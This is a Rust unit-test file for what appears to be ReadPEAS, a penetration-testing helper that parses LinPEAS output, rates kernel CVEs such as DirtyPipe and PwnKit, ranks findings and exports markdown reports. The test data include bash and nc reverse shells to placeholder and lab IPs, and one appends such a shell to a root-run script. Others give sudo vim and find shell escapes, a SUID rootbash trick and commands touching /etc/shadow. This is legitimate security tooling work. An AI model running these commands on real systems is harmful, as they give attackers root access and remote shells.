// ── kernel_exploit ────────────────────────────────────────────────────────────

#[test]
fn kernel_dirtypipe_range() {
    let f = kernel_exploit::analyze("Linux version 5.13.0-39-generic\n[+] [CVE-2022-0847] DirtyPipe\n");
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].cve.as_deref(), Some("CVE-2022-0847"));
    assert_eq!(f[0].severity, "CRITICAL");

    let f = kernel_exploit::analyze("Linux version 5.16.15-generic\n[+] [CVE-2022-0847] DirtyPipe\n");
    assert_eq!(f[0].severity, "INFO");

    let f = kernel_exploit::analyze("[+] [CVE-2022-0847] DirtyPipe\n");
    assert_eq!(f[0].severity, "HIGH");

    // backport boundaries
    let f = kernel_exploit::analyze("Linux version 5.15.25\n[+] [CVE-2022-0847] DirtyPipe\n");
    assert_eq!(f[0].severity, "INFO");
    let f = kernel_exploit::analyze("Linux version 5.10.102\n[+] [CVE-2022-0847] DirtyPipe\n");
    assert_eq!(f[0].severity, "INFO");
}

#[test]
fn kernel_pwnkit_and_baron() {
    let f = kernel_exploit::analyze("[+] [CVE-2021-4034] PwnKit\n-rwsr-xr-x 1 root root 31032 May 26 2021 /usr/bin/pkexec\n");
    assert_eq!(f[0].severity, "CRITICAL");
    let f = kernel_exploit::analyze("[+] [CVE-2021-4034] PwnKit\n-rwxr-xr-x 1 root root 31032 May 26 2021 /usr/bin/pkexec\n");
    assert_eq!(f[0].severity, "INFO");

    let f = kernel_exploit::analyze("Sudo version 1.8.31\n[+] [CVE-2021-3156] sudo Baron Samedit\n");
    assert_eq!(f[0].severity, "CRITICAL");
    let f = kernel_exploit::analyze("Sudo version 1.9.5p2\n[+] [CVE-2021-3156] sudo Baron Samedit\n");
    assert_eq!(f[0].severity, "INFO");
}

#[test]
fn kernel_curated_only_and_dirtycow() {
    let text = "[+] [CVE-2021-4034] PwnKit\n-rwsr-xr-x 1 root root 31032 May 26 2021 /usr/bin/pkexec\n\n[+] [CVE-2021-3156] sudo Baron Samedit\n\nSudo version 1.8.31\n\n[+] [CVE-2021-22555] Netfilter heap out-of-bounds write\n\n[+] [CVE-2017-5618] setuid screen v4.5.0 LPE\n";
    let findings = kernel_exploit::analyze(text);
    let cves: Vec<&str> = findings.iter().filter_map(|f| f.cve.as_deref()).collect();
    assert_eq!(cves.len(), 2);
    assert!(cves.contains(&"CVE-2021-4034"));
    assert!(cves.contains(&"CVE-2021-3156"));

    let f = kernel_exploit::analyze("[+] [CVE-2016-5195] DirtyCow\n");
    assert_eq!(f[0].severity, "CRITICAL");
    assert!(kernel_exploit::analyze("[+] [CVE-2021-22555] Netfilter\n").is_empty());
}

// ── terminal / priority / markdown ────────────────────────────────────────────

#[test]
fn ip_port_injection() {
    assert_eq!(
        inject_ip_port("bash -i >& /dev/tcp/LHOST/LPORT 0>&1", Some("10.10.10.10"), 9001),
        "bash -i >& /dev/tcp/10.10.10.10/9001 0>&1"
    );
    assert_eq!(
        inject_ip_port("bash -i >& /dev/tcp/LHOST/LPORT 0>&1", None, 4444),
        "bash -i >& /dev/tcp/LHOST/LPORT 0>&1"
    );
    assert_eq!(inject_ip_port("nc LHOST LPORT", Some("1.2.3.4"), 4444), "nc 1.2.3.4 4444");
    let r = inject_ip_port("echo LHOST:LPORT; connect LHOST LPORT", Some("10.0.0.1"), 1234);
    assert!(!r.contains("LHOST") && !r.contains("LPORT"));
}

fn finding(ftype: &str, severity: &str, commands: &[&str]) -> Finding {
    Finding {
        ftype: ftype.to_string(),
        severity: severity.to_string(),
        commands: commands.iter().map(|s| s.to_string()).collect(),
        ..Default::default()
    }
}

#[test]
fn priority_primary_commands() {
    // writable_exec_script: run after first comment
    let f = finding(
        "writable_exec_script",
        "HIGH",
        &[
            "cat /etc/update-motd.d/* 2>/dev/null | grep -F '/opt/cube/cube.sh'",
            "grep -r '/opt/cube/cube.sh' /etc/cron* /etc/rc* /etc/init.d/ 2>/dev/null",
            "# If called by root — append a reverse shell:",
            "echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> /opt/cube/cube.sh",
            "# Then trigger by SSHing in or waiting for cron/service restart",
        ],
    );
    assert_eq!(
        get_primary_commands(&f),
        vec!["echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> /opt/cube/cube.sh"]
    );

    // suid with leading comment → ineligible
    let f = finding(
        "suid",
        "HIGH",
        &["# Unknown SUID binary — investigate manually", "strings /usr/bin/notabin"],
    );
    assert!(get_primary_commands(&f).is_empty());

    // path_hijack / group ineligible
    assert!(get_primary_commands(&finding("path_hijack", "HIGH", &["echo x"])).is_empty());
    assert!(get_primary_commands(&finding("group", "HIGH", &["cat /etc/shadow"])).is_empty());

    // sudo → first command
    let f = finding("sudo", "CRITICAL", &["sudo vim -c ':!/bin/bash'", "sudo vim -c ':py ...'"]);
    assert_eq!(get_primary_commands(&f), vec!["sudo vim -c ':!/bin/bash'"]);

    // capabilities skips leading comment
    let f = finding(
        "capabilities",
        "CRITICAL",
        &[
            "# /usr/bin/foo has cap_setuid+ep - manual exploit:",
            "cp /bin/bash /tmp/rootbash && /usr/bin/foo -c 'chmod +s /tmp/rootbash' && /tmp/rootbash -p",
        ],
    );
    assert_eq!(
        get_primary_commands(&f),
        vec!["cp /bin/bash /tmp/rootbash && /usr/bin/foo -c 'chmod +s /tmp/rootbash' && /tmp/rootbash -p"]
    );

    // writable_file /etc/shadow ineligible; /etc/passwd first two; /etc/sudoers all
    let mut f = finding(
        "writable_file",
        "CRITICAL",
        &["grep root /etc/shadow", "cp /etc/shadow /tmp/shadow.bak", "sed -i '...' /etc/shadow"],
    );
    f.file = Some("/etc/shadow".to_string());
    assert!(get_primary_commands(&f).is_empty());
    f.file = Some("/etc/passwd".to_string());
    assert_eq!(get_primary_commands(&f).len(), 2);
    f.file = Some("/etc/sudoers".to_string());
    assert_eq!(get_primary_commands(&f).len(), 3);
}

#[test]
fn priority_select_best_and_top() {
    let mut a = finding("group", "CRITICAL", &["cat /etc/shadow"]);
    a.primary_command = Some(vec![]);
    let mut b = finding("writable_exec_script", "HIGH", &["echo x"]);
    b.primary_command = Some(vec!["echo x".into()]);
    let ab = [a.clone(), b.clone()];
    let (best, manual_only) = select_best(&ab);
    assert!(!manual_only);
    assert_eq!(best.unwrap().ftype, "writable_exec_script");

    let mut c = finding("group", "HIGH", &["cat /etc/shadow"]);
    c.primary_command = Some(vec![]);
    let cs = [c];
    let (best, manual_only) = select_best(&cs);
    assert!(manual_only);
    assert_eq!(best.unwrap().ftype, "group");

    let mut d = finding("sudo", "INFO", &[]);
    d.primary_command = Some(vec![]);
    let ds = [d];
    assert!(select_best(&ds).0.is_none());

    // top ordering: CRITICAL before HIGH, tie by module priority
    let mut s1 = finding("sudo", "CRITICAL", &["sudo vim -c ':shell'"]);
    s1.primary_command = Some(vec!["sudo vim -c ':shell'".into()]);
    let mut s2 = finding("suid", "CRITICAL", &["/usr/bin/find . -exec /bin/bash -p \\; -quit"]);
    s2.primary_command = Some(vec!["/usr/bin/find . -exec /bin/bash -p \\; -quit".into()]);
    let mut s3 = finding("writable_exec_script", "HIGH", &["echo x"]);
    s3.primary_command = Some(vec!["echo x".into()]);
    let all = [s3, s2, s1];
    let top = select_top(&all, 3);
    assert_eq!(top.len(), 3);
    assert_eq!(top[0].ftype, "sudo");
    assert_eq!(top[1].ftype, "suid");
    assert_eq!(top[2].ftype, "writable_exec_script");
}

#[test]
fn markdown_export_creates_file() {
    // run in a unique temp dir
    let dir = std::env::temp_dir().join(format!("readpeas-test-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let old = std::env::current_dir().unwrap();
    std::env::set_current_dir(&dir).unwrap();

    let mut f1 = Finding {
        ftype: "sudo".into(),
        severity: "CRITICAL".into(),
        binary: Some("vim".into()),
        full_path: Some("/usr/bin/vim".into()),
        nopasswd: Some(true),
        commands: vec!["sudo /usr/bin/vim -c ':!/bin/sh'".into()],
        ..Default::default()
    };
    f1.primary_command = Some(vec![]);
    let f2 = Finding {
        ftype: "capabilities".into(),
        severity: "HIGH".into(),
        binary: Some("ping".into()),
        full_path: Some("/usr/bin/ping".into()),
        caps: Some("cap_net_raw+ep".into()),
        commands: vec![],
        ..Default::default()
    };
    let result = ExtractResult {
        os: "linux".into(),
        total: 2,
        findings: vec![f1, f2],
        error: None,
        ..Default::default()
    };

    let md_name = readpeas::markdown::write_markdown(&result, Some("linpeas.txt")).unwrap();
    assert_eq!(md_name, "linpeas.md");
    let content = std::fs::read_to_string(dir.join("linpeas.md")).unwrap();
    assert!(content.contains("# ReadPEAS Report"));
    assert!(content.contains("## CRITICAL"));
    assert!(content.contains("## HIGH"));
    assert!(content.contains("### sudo"));
    assert!(content.contains("sudo /usr/bin/vim"));
    assert!(!content.contains("## INFO"));

    std::env::set_current_dir(old).unwrap();
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn python_repr_basic() {
    assert_eq!(python_repr("secret"), "'secret'");
    assert_eq!(python_repr("it's"), "\"it's\"");
    assert_eq!(python_repr("a\\b"), "'a\\\\b'");
}
